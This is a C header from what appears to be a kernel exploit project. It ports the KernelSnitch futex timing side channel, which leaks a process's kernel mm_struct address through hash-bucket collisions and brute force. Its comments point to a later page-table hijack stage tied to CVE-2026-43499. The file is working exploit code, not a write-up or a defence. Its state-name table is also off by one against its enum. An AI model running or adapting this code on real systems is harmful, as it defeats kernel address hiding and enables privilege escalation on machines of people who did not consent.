/* SPDX-License-Identifier: AGPL-3.0-only
 * KernelSnitch port: derived from ghostlock-pd2118c (AGPL-3.0) and
 * yijiacloud/ghostlock-cve-2026-43499-4.19-k40 (Apache-2.0). See NOTICE. */
#pragma once

#include "timeutils.h"
#include "utils.h"
#include "futex_hash.h"

#include <linux/futex.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>
#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
#include <pthread.h>

#if !defined(__ARM) && !defined(__INTEL) && !defined(__AMD)
#define __INTEL
#endif

#define FUTEX_SZ (64ULL<<30)
#define FUTEX_MMAP_SZ (1ULL<<30)
#ifndef PAGE_SIZE
#define PAGE_SIZE 4096
#endif
#ifndef KS_PAGE_SIZE
#define KS_PAGE_SIZE PAGE_SIZE
#endif
#define APPENDED_FUTEXES 1024
#ifndef KSNITCH_GROWTH_MULT
#define KSNITCH_GROWTH_MULT 4
#endif
#ifndef KS_COLLIDER_MAX
#define KS_COLLIDER_MAX 16
#endif
#ifndef KERNELSNITCH_THRESHOLD_MULT
#define KERNELSNITCH_THRESHOLD_MULT 5
#endif
#ifndef KS_SCAN_STRIDE
#define KS_SCAN_STRIDE 64
#endif
#define MULITPLE 2
#if defined(__INTEL) || defined(__AMD)
#define IDENTITY_START 0xffff888000000000ULL
#define IDENTITY_END   0xffffc88000000000ULL
#define COARSE_SZ (1ULL << 30)
#elif defined(__ARM)
#define VA_BITS 39
#if VA_BITS==39
#ifndef KERNELSNITCH_IDENTITY_START
#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#endif
#ifndef KERNELSNITCH_IDENTITY_END
#define KERNELSNITCH_IDENTITY_END (KERNELSNITCH_IDENTITY_START + (64ULL<<30))
#endif
#define IDENTITY_START KERNELSNITCH_IDENTITY_START
#define IDENTITY_END   KERNELSNITCH_IDENTITY_END
// #define IDENTITY_END   0xffffffc000000000ULL
#elif VA_BITS==48
#define IDENTITY_START 0xffff000000000000ULL
#define IDENTITY_END   0xffff800000000000ULL
#else
#error "Unsupported VA_BITS (expected 39 or 48)"
#endif
#define COARSE_SZ (1ULL << 30)
#endif

enum kernelsnitch_state {
    KERNELSNITCH_NOT_INIT = 0,
    KERNELSNITCH_INIT,
    KERNELSNITCH_COLLISIONS_FOUND,
    KERNELSNITCH_COLLISIONS_NOT_FOUND,
    KERNELSNITCH_MM_FOUND,
    KERNELSNITCH_MM_NOT_FOUND,
    KERNELSNITCH_LAST,
};
char *kernelsnitch_strings[KERNELSNITCH_LAST] = {
    "not initialized",
    "initialized",
    "collisions found",
    "mm_struct found",
    "mm_struct not found",
};

struct kernelsnitch_shared_state {
    volatile size_t mm_struct_sz;
    volatile size_t mm_slab_order;
    volatile size_t verbose;

    size_t collisions;
    size_t thread_cnt;
    size_t cpu_cnt;
    size_t futex_hash_table_size;
    size_t total_futexes;

    volatile unsigned char *futexes;
    volatile unsigned char inc_futex[KS_PAGE_SIZE];

    volatile size_t *futex_addrs;
    volatile size_t *times;
    volatile size_t found;
    volatile size_t mm_struct;
    volatile size_t verified_cnt;

    pthread_t *tids;
    size_t identity_diff;

    enum kernelsnitch_state state;

    int mte_enabled;
};

#define WAIT() do { for (size_t i = 0; i < 2; ++i) sched_yield(); } while (0)

/**
 * FUTEX syscall
 */
static int __futex(unsigned int *uaddr, int futex_op, unsigned int val, const struct timespec *timeout, unsigned int *uaddr2, unsigned int val3)
{
    return syscall(SYS_futex, uaddr, futex_op, val, timeout, uaddr2, val3);
}

/**
 * Do a private futex wait to increase the hash bucket of futex_hash(ks->inc_futex[id], current->mm_struct)
 * @arg arg.ks: shared KernelSnitch state
 * @arg arg.id: identifier of the futex user-space address to be used for the increase
 */
struct inc_arg {
    struct kernelsnitch_shared_state *ks;
    size_t id;
};
static void *__do_increase(void *arg)
{
    struct inc_arg *inc_arg = (struct inc_arg *)arg;
    struct kernelsnitch_shared_state *ks = inc_arg->ks;
    size_t id = inc_arg->id;
    SYSCHK(__futex((unsigned int *)&ks->inc_futex[id], FUTEX_WAIT_PRIVATE, 0, NULL, NULL, 0));
    free(inc_arg);
    return 0;
}

/**
 * Creates threads and put them to sleep to increase the chain of a hash bucket
 * @arg ks: shared KernelSnitch state
 * @arg id: identifier of the futex user-space address to be used for the increase
 * @arg amount: increase
 */
static void __increase(struct kernelsnitch_shared_state *ks, size_t id, size_t amount)
{
    pthread_t tid;
    for (size_t i = 0; i < amount; ++i) {
        struct inc_arg *inc_arg = calloc(1, sizeof(struct inc_arg));
        inc_arg->id = id;
        inc_arg->ks = ks;
        SYSCHK(pthread_create(&tid, 0, __do_increase, (void *)inc_arg));
    }
    WAIT();
}

/**
 * Simple compare
 */
#define REPEAT_MEASUREMENT 128
#define AVERAGE (1<<3)
static int __compare(const void *a, const void *b)
{
    return (*(size_t *)a - *(size_t *)b);
}

/**
 * Performs the non-destructive traversal of the hashbucket futex_hash(futex_addr, current->mm_struct)
 * @arg futex_addr: user-space address of the futex (required only to be a mapped memory)
 * @return averaged time of the futex wait operation
 */
static size_t __measure(size_t futex_addr)
{
    size_t t0;
    size_t t1;
    size_t time = 0;
    // do some simple signal processing and reject bad ones
    size_t __times[REPEAT_MEASUREMENT];
    for (size_t l = 0; l < REPEAT_MEASUREMENT; ++l) {
        sched_yield();
        t0 = rdtsc_begin();
        SYSCHK(__futex((unsigned int *)futex_addr, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0));
        t1 = rdtsc_end();
        __times[l] = t1 - t0;
    }
    qsort(__times, REPEAT_MEASUREMENT, sizeof(size_t), __compare);
    for (size_t l = 0; l < AVERAGE; ++l)
        time += __times[l];
    time /= AVERAGE;
    return time;
}

/**
 * Performs the bruteforce leak in the range [start, end]
 * @arg arg.ks: shared KernelSnitch state
 * @arg arg.range: range of the bruteforce attempt
 */
struct range {
    size_t id;
    size_t start;
    size_t end;
};
struct mm_leak_arg {
    struct kernelsnitch_shared_state *ks;
    struct range range;
};
extern size_t ks_override_threshold_mult;
extern size_t ks_override_slab_order;
extern size_t ks_override_missing;
extern size_t ks_override_hashsize;
extern size_t ks_override_stride_a;
extern size_t ks_override_stride_b;

struct ks_score_arg {
    struct kernelsnitch_shared_state *ks;
    size_t start, end, nver;
    size_t best, bestaddr;
};

/* 多线程打分扫描：按 64 字节步进枚举所有可能 mm_struct 地址
 * （SLAB_HWCACHE_ALIGN 保证 64B 对齐，不依赖 slab order/size/stride）。
 * 第一对碰撞做剪枝，再逐个比较其余碰撞；得分最高者即 mm_struct。 */
static void *__mm_score_worker(void *arg)
{
    struct ks_score_arg *a = (struct ks_score_arg *)arg;
    struct kernelsnitch_shared_state *ks = a->ks;
    size_t nver = a->nver;
    a->best = 0;
    a->bestaddr = (size_t)-1;
    for (size_t cand = a->start; cand < a->end; cand += KS_SCAN_STRIDE) {
        uint32_t h0 = futex_hash(ks->futex_addrs[0], cand);
        if (futex_hash(ks->futex_addrs[1], cand) != h0) continue;
        size_t score = 1;
        for (size_t i = 2; i < nver; ++i) {
            if (futex_hash(ks->futex_addrs[i], cand) == h0) score++;
        }
        if (score > a->best) {
            a->best = score;
            a->bestaddr = cand;
        }
        if (score + 1 >= nver) break;   /* 所有碰撞都一致 */
    }
    return 0;
}

/* 同一 boot 内后续泄漏的扫描提示（mm 对象通常聚集在数 GB 区域内） */
static size_t ks_hint_addr = 0;
static int ks_hint_valid = 0;
void ks_scan_set_hint(size_t addr) { ks_hint_addr = addr; ks_hint_valid = 1; }
/* Gate 7 diagnostics: last __mm_score_range result (process-local, read by util.c). */
size_t ks_last_best_score = 0;
size_t ks_last_need = 0;
size_t ks_last_scan_start = 0;
size_t ks_last_scan_end = 0;
int ks_last_scan_found = 0;

static void __mm_score_range(struct kernelsnitch_shared_state *ks, size_t start, size_t end, size_t nver)
{
    size_t need = nver - 1;
    if (need < 5) need = 5;
    size_t nthread = ks->thread_cnt ? ks->thread_cnt : 1;
    size_t span = (end - start) / nthread;
    span &= ~(size_t)(KS_SCAN_STRIDE - 1);
    if (!span) span = KS_SCAN_STRIDE;
    struct ks_score_arg *args = (struct ks_score_arg *)SYSCHK(calloc(nthread, sizeof(struct ks_score_arg)));
    pthread_t *tids = (pthread_t *)SYSCHK(calloc(nthread, sizeof(pthread_t)));
    size_t launched = 0;
    for (size_t t = 0; t < nthread; ++t) {
        args[t].ks = ks;
        args[t].start = start + span * t;
        args[t].end = start + span * (t + 1);
        if (t == nthread - 1 || args[t].end > end) args[t].end = end;
        args[t].nver = nver;
        if (args[t].start >= end) { args[t].start = args[t].end = end; tids[t] = 0; continue; }
        if (pthread_create(&tids[t], 0, __mm_score_worker, &args[t])) {
            pr_warning("score scan thread %zu failed\n", t);
            tids[t] = 0;
            args[t].start = args[t].end = end;
            continue;
        }
        launched++;
    }
    for (size_t t = 0; t < nthread; ++t) if (tids[t]) pthread_join(tids[t], 0);
    size_t best_score = 0, best_addr = (size_t)-1;
    for (size_t t = 0; t < nthread; ++t) {
        if (args[t].best > best_score) { best_score = args[t].best; best_addr = args[t].bestaddr; }
    }
    free(args); free(tids);
    ks_last_best_score = best_addr != (size_t)-1 ? best_score + 1 : 0;
    ks_last_need = need;
    ks_last_scan_start = start;
    ks_last_scan_end = end;
    ks_last_scan_found = (best_addr != (size_t)-1 && best_score + 1 >= need) ? 1 : 0;
    if (best_addr != (size_t)-1 && best_score + 1 >= need) {
        ks->mm_struct = best_addr;
        ks->found = 1;
        if (ks->verbose) pr_info("mm_struct %016zx (score %zu/%zu, %zu thr, range %016zx-%016zx)\n",
                                 best_addr, best_score + 1, nver, launched, start, end);
    } else if (ks->verbose) {
        pr_info("score range %016zx-%016zx: best=%zu/%zu (need %zu)\n",
                start, end, best_addr != (size_t)-1 ? best_score + 1 : 0, nver, need);
    }
}

static void __mm_score_scan(struct kernelsnitch_shared_state *ks)
{
    size_t nver = ks->verified_cnt;
    if (nver < 1) nver = 1;
    if (nver > KS_COLLIDER_MAX) nver = KS_COLLIDER_MAX;
    if (nver < 4) { pr_warning("score scan: only %zu colliders, need >=4\n", nver); return; }
    /* 先扫描 hint 附近 ±4GB（同 boot 内 mm 聚集），失败再全量 */
    if (ks_hint_valid && !ks->found) {
        size_t hs = ks_hint_addr & ~(size_t)(0x40000000 - 1);
        size_t lo = hs > 0x100000000ULL ? hs - 0x100000000ULL : IDENTITY_START;
        size_t hi = hs + 0x100000000ULL;
        if (lo < IDENTITY_START) lo = IDENTITY_START;
        if (hi > IDENTITY_END) hi = IDENTITY_END;
        __mm_score_range(ks, lo, hi, nver);
    }
    if (!ks->found) __mm_score_range(ks, IDENTITY_START, IDENTITY_END, nver);
}

struct kernelsnitch_shared_state *kernelsnitch_setup(size_t __mm_struct_sz, size_t __mm_slab_order, size_t __thread_cnt, size_t __collision_cnt, size_t __verbose, size_t __mte_enabled)
{
    struct kernelsnitch_shared_state *ks = SYSCHK(mmap(0, sizeof(struct kernelsnitch_shared_state), PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->mm_struct = -1;
    ks->mm_struct_sz = __mm_struct_sz;
    ks->mm_slab_order = __mm_slab_order;
    ks->cpu_cnt = sysconf(_SC_NPROCESSORS_ONLN)*2;
    ks->thread_cnt = __thread_cnt;
    ks->collisions = __collision_cnt;
    ks->verbose = __verbose;
    ks->mte_enabled = __mte_enabled;

    // unfortunately I have to use a the kernelsnitch_shared_state and mmap(shared) as find collisions and bruteforce might be in different processes!!!
    ks->futex_hash_table_size = 256*sysconf(_SC_NPROCESSORS_ONLN);
    ks->total_futexes = ks->futex_hash_table_size*ks->collisions*MULITPLE;
    ks->times = (volatile size_t *)SYSCHK(mmap(0, sizeof(size_t)*ks->total_futexes, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->tids = (pthread_t *)SYSCHK(mmap(0, sizeof(pthread_t)*ks->thread_cnt, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->futexes = SYSCHK(mmap(0, FUTEX_SZ, PROT_NONE, MAP_ANON|MAP_PRIVATE|MAP_NORESERVE, -1, 0));
    for (size_t addr = 0; addr < FUTEX_SZ; addr += FUTEX_MMAP_SZ)
        SYSCHK(mmap((void *)((size_t)ks->futexes + addr), FUTEX_MMAP_SZ, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED|MAP_FIXED, -1, 0));
    ks->identity_diff = ((IDENTITY_END - IDENTITY_START)/ks->thread_cnt);

    ks->futex_addrs = (volatile size_t *)SYSCHK(mmap(0, sizeof(size_t)*(ks->collisions + 1), PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));

    if (ks->verbose) pr_info("parameters cpu (%zd) mm_struct sz (%zx) mm slab order (%zd) thread cnt (%zd) collisions (%zd) mte %s\n",
        ks->cpu_cnt,
        ks->mm_struct_sz,
        ks->mm_slab_order,
        ks->thread_cnt,
        ks->collisions,
        ks->mte_enabled ? "enabled" : "disabled");
    pin_to_core(0);
    futex_init();

    ks->state = KERNELSNITCH_INIT;
    return ks;
}

/**
 * Find collisions for different user space futex addresses within one process and the piled-up hash bucket
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_find_collisions(struct kernelsnitch_shared_state *ks)
{
    #define ID 128
    size_t count = 0;
    size_t wanted;
    size_t futex_addr;
    size_t id;
    ASSERT_pr((ks->state == KERNELSNITCH_INIT), "wrong state\n");
    ASSERT_pr((ks->collisions >= 2), "need at least one collision\n");
    wanted = ks->collisions - 1;
    const size_t threshold_mult = ks_override_threshold_mult ? ks_override_threshold_mult : KERNELSNITCH_THRESHOLD_MULT;

    /* 稳健空桶基线：多次探测取最小值 */
    size_t approx_time = __measure((size_t)&ks->futexes[0]);
    for (int probe = 1; probe < 6; probe++) {
        size_t t = __measure((size_t)&ks->futexes[KS_PAGE_SIZE + 8 + probe * 64]);
        if (t < approx_time) approx_time = t;
    }
    ks->futex_addrs[0] = (size_t)&ks->inc_futex[ID];
    if (ks->verbose) pr_info("target    %016zx\n", ks->futex_addrs[0]);

    /* 阶段 1：堆桶之前的唤醒耗时基线 */
    size_t total = ks->total_futexes;
    size_t *t_before = (size_t *)calloc(total, sizeof(size_t));
    if (!t_before) { ks->state = KERNELSNITCH_COLLISIONS_NOT_FOUND; return; }
    for (size_t i = 2; i < total; ++i) {
        id = (i * KS_PAGE_SIZE) | (i * 8 % KS_PAGE_SIZE);
        if (id >= FUTEX_SZ) break;
        t_before[i] = __measure((size_t)&ks->futexes[id]);
    }

    /* 堆桶并等待其真正稳定 */
    __increase(ks, ID, APPENDED_FUTEXES);
    if (ks->verbose) pr_info("start finding collisisons\n");
    size_t pile_t = 0;
    for (int spin = 0; spin < 700; ++spin) {
        pile_t = __measure(ks->futex_addrs[0]);
        if (pile_t > approx_time * 20) break;
        usleep(3000);
    }
    if (ks->verbose) pr_info("pile settled: pile_t=%zu baseline=%zu\n", pile_t, approx_time);

    size_t threshold = approx_time * threshold_mult;
    if (pile_t / 4 > threshold) threshold = pile_t / 4;
    if (ks->verbose) pr_info("collision threshold approx=%zu thr=%zu\n", approx_time, threshold);

    /* 阶段 2：堆桶后测量；要求"慢且相对堆桶前增长" */
    #define CANDS_MAX 1024
    static size_t cand_t[CANDS_MAX];
    static size_t cand_a[CANDS_MAX];
    size_t ncand = 0, slow_cnt = 0, grown_total = 0;
    for (size_t i = 2; i < total; ++i) {
        id = (i * KS_PAGE_SIZE) | (i * 8 % KS_PAGE_SIZE);
        if (id >= FUTEX_SZ) break;
        futex_addr = (size_t)&ks->futexes[id];
        ks->times[i] = __measure(futex_addr);
        if (ks->times[i] > threshold) {
            slow_cnt++;
            if (ks->times[i] > t_before[i] * KSNITCH_GROWTH_MULT) {
                grown_total++;
                if (ncand < CANDS_MAX) { cand_t[ncand] = ks->times[i]; cand_a[ncand] = futex_addr; ncand++; }
            }
        }
    }
    /* 取最慢的候选优先 */
    for (size_t a = 0; a < ncand; ++a) {
        size_t best = a;
        for (size_t b = a + 1; b < ncand; ++b) if (cand_t[b] > cand_t[best]) best = b;
        size_t t = cand_t[a], ad = cand_a[a];
        cand_t[a] = cand_t[best]; cand_a[a] = cand_a[best];
        cand_t[best] = t; cand_a[best] = ad;
    }
    /* 中位数复测：单次慢不可靠 */
    #define VERIFY_REPS 5
    size_t survivors = 0;
    for (size_t a = 0; a < ncand; ++a) {
        size_t reps[VERIFY_REPS];
        for (int r = 0; r < VERIFY_REPS; ++r) reps[r] = __measure(cand_a[a]);
        for (int i = 1; i < VERIFY_REPS; ++i) {
            size_t v = reps[i]; int j = i - 1;
            while (j >= 0 && reps[j] > v) { reps[j+1] = reps[j]; j--; }
            reps[j+1] = v;
        }
        size_t med = reps[VERIFY_REPS/2];
        if (med > threshold) { cand_t[survivors] = med; cand_a[survivors] = cand_a[a]; survivors++; }
    }
    for (size_t a = 0; a < survivors && count < KS_COLLIDER_MAX; ++a) {
        size_t best = a;
        for (size_t b = a + 1; b < survivors; ++b) if (cand_t[b] > cand_t[best]) best = b;
        size_t t = cand_t[a], ad = cand_a[a];
        cand_t[a] = cand_t[best]; cand_a[a] = cand_a[best];
        cand_t[best] = t; cand_a[best] = ad;
        count++;
        ks->futex_addrs[count] = cand_a[a];
        if (ks->verbose) pr_info("  %016zx (median=%zu)\n", cand_a[a], cand_t[a]);
    }
    if (ks->verbose)
        pr_info("phase2 slow>thr=%zu grown=%zu verified=%zu picked=%zu\n", slow_cnt, grown_total, survivors, count);
    ks->verified_cnt = count;
    free(t_before);
    /* 在返回（以及后续 sync/hijack）之前唤醒堆桶线程并等待它们退出：
     * 此时 mm->pgd 仍是真实 PGD，线程 do_exit 安全；这样可避免 2048 个阻塞
     * 线程长期残留导致后续阶段内存压力/OOM 杀掉已 hijack 的 agent（其 mm
     * 销毁时会用假 PGD 破坏页表）。300ms 足够大多数线程完成退出。 */
    __futex((unsigned int *)&ks->inc_futex[ID], FUTEX_WAKE_PRIVATE,
            APPENDED_FUTEXES + 16, NULL, NULL, 0);
    /* 等待所有堆桶线程真正退出（/proc/self/task 只剩主线程）后再返回，
     * 否则后续 munmap futex 大区会让尚未退出的线程用户态缺页 -> 整个进程死。 */
    for (int drain = 0; drain < 200; drain++) {
      DIR *d = opendir("/proc/self/task");
      int ntask = 0;
      if (d) {
        struct dirent *de;
        while ((de = readdir(d)) != NULL)
          if (de->d_name[0] != '.') ntask++;
        closedir(d);
      }
      if (ntask <= 2) break;
      usleep(10000);
    }
    usleep(100000);

    if (count >= 5) {
        if (ks->verbose) pr_info("found %zd collisisons (wanted %zu)\n", count, wanted);
        ks->state = KERNELSNITCH_COLLISIONS_FOUND;
    } else {
        pr_warning("only found %zd collisions -> cannot continue\n", count);
        ks->state = KERNELSNITCH_COLLISIONS_NOT_FOUND;
    }
}

size_t kernelsnitch_found_collisions(struct kernelsnitch_shared_state *ks)
{
    ASSERT_pr((ks->state == KERNELSNITCH_COLLISIONS_FOUND || ks->state == KERNELSNITCH_COLLISIONS_NOT_FOUND), "wrong state\n");
    return ks->state == KERNELSNITCH_COLLISIONS_FOUND;
}

/**
 * Brute-forcing phase, where it tests all mm_struct candidates and matches the hash collisions for this current candidate with the observed user space futex addresses
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_bruteforce(struct kernelsnitch_shared_state *ks)
{
    ASSERT_pr((ks->state == KERNELSNITCH_COLLISIONS_FOUND), "wrong state\n");
    if (ks->verbose) pr_info("start bruteforcing\n");
    reset_cpu_pin();
    __mm_score_scan(ks);
    ks->state = ks->found ? KERNELSNITCH_MM_FOUND : KERNELSNITCH_MM_NOT_FOUND;
}

size_t kernelsnitch_cleanup(struct kernelsnitch_shared_state *ks)
{
    ASSERT_pr((ks->state == KERNELSNITCH_MM_FOUND || ks->state == KERNELSNITCH_MM_NOT_FOUND), "wrong state\n");
    munmap((void *)ks->times, sizeof(size_t)*ks->total_futexes);
    ks->times = 0;
    munmap((void *)ks->tids, sizeof(pthread_t)*ks->thread_cnt);
    ks->tids = 0;
    munmap((void *)ks->futex_addrs, sizeof(size_t)*(ks->collisions + 1));
    ks->futex_addrs = 0;
    munmap((void *)ks->futexes, FUTEX_SZ);
    ks->futexes = 0;
    size_t ret = ks->mm_struct;
    if (ks->verbose) pr_info("done\n");
    munmap(ks, sizeof(struct kernelsnitch_shared_state));
    return ret;
}

/**
 * Performs KernelSnitch
 * @arg __mm_struct_sz: sizeof(mm_struct) needed for the bruteforcing phase
 * @arg __mm_slab_order: the order of the mm_struct slab
 * @arg __thread_cnt: thread count used for the bruteforcing phase
 * @arg __collision_cnt: collision count to then try to correlate the mm_struct address to the user addresses
 * @arg __verbose: amount of print info (1...enabled; 0...disabled)
 * @arg __mte_enabled: is mte enabled on the victim system (1...enabled; 0...disabled)
 * @return the found mm_struct or -1 for not found
 */
size_t kernelsnitch_param(size_t __mm_struct_sz, size_t __mm_slab_order, size_t __thread_cnt, size_t __collision_cnt, size_t __verbose, size_t __mte_enabled)
{
    struct kernelsnitch_shared_state *ks = kernelsnitch_setup(__mm_struct_sz, __mm_slab_order, __thread_cnt, __collision_cnt, __verbose, __mte_enabled);
    if (ks->verbose) pr_info("===============================================\n");
    kernelsnitch_find_collisions(ks);
    if (ks->verbose) pr_info("===============================================\n");
    kernelsnitch_bruteforce(ks);
    if (ks->verbose) pr_info("===============================================\n");
    return kernelsnitch_cleanup(ks);
}

/**
 * Prints the current execution state KernelSnitch is in
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_print_state(struct kernelsnitch_shared_state *ks)
{
    pr_info("ks state: %s\n", kernelsnitch_strings[ks->state]);
}

/**
 * Prints the found collisions
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_print_collisions(struct kernelsnitch_shared_state *ks)
{
    pr_info("collisions:\n");
    for (size_t i = 2; i < ks->collisions; ++i) {
        size_t addr = ks->futex_addrs[i];
        pr_info("  %016zx\n", addr);
    }
}

/**
 * KernelSnitch
 * @arg __mm_struct_sz: sizeof(mm_struct) needed for the bruteforcing phase
 * @return: the found mm_struct address
 */
size_t kernelsnitch(size_t __mm_struct_sz, size_t __mm_slab_order)
{
    return kernelsnitch_param(__mm_struct_sz, __mm_slab_order, sysconf(_SC_NPROCESSORS_ONLN)*2, 16, 0, 0);
}
